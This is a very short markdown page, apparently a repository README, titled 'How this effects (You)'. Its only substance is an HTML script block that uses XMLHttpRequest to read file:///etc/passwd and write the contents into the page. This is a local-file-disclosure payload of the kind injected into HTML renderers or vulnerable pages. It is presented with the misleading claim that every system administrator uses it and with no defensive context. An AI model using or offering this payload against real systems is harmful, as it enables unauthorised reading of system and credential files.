# How this effects (You)
![doc](https://github.com/TheProdigyLeague/NYSE_AKAM/assets/30985576/1769b27b-06ea-4eea-8050-98036bb7d1e7)

***

⮕ Every Sys_Admin uses Script
```
<script>
    exfil = new XMLHttpRequest();
    exfil.open("GET","file:///etc/passwd");
    exfil.send();
    exfil.onload = function(){document.write(this.responseText);}
    exfil.onerror = function(){document.write('failed!')}
</script>

```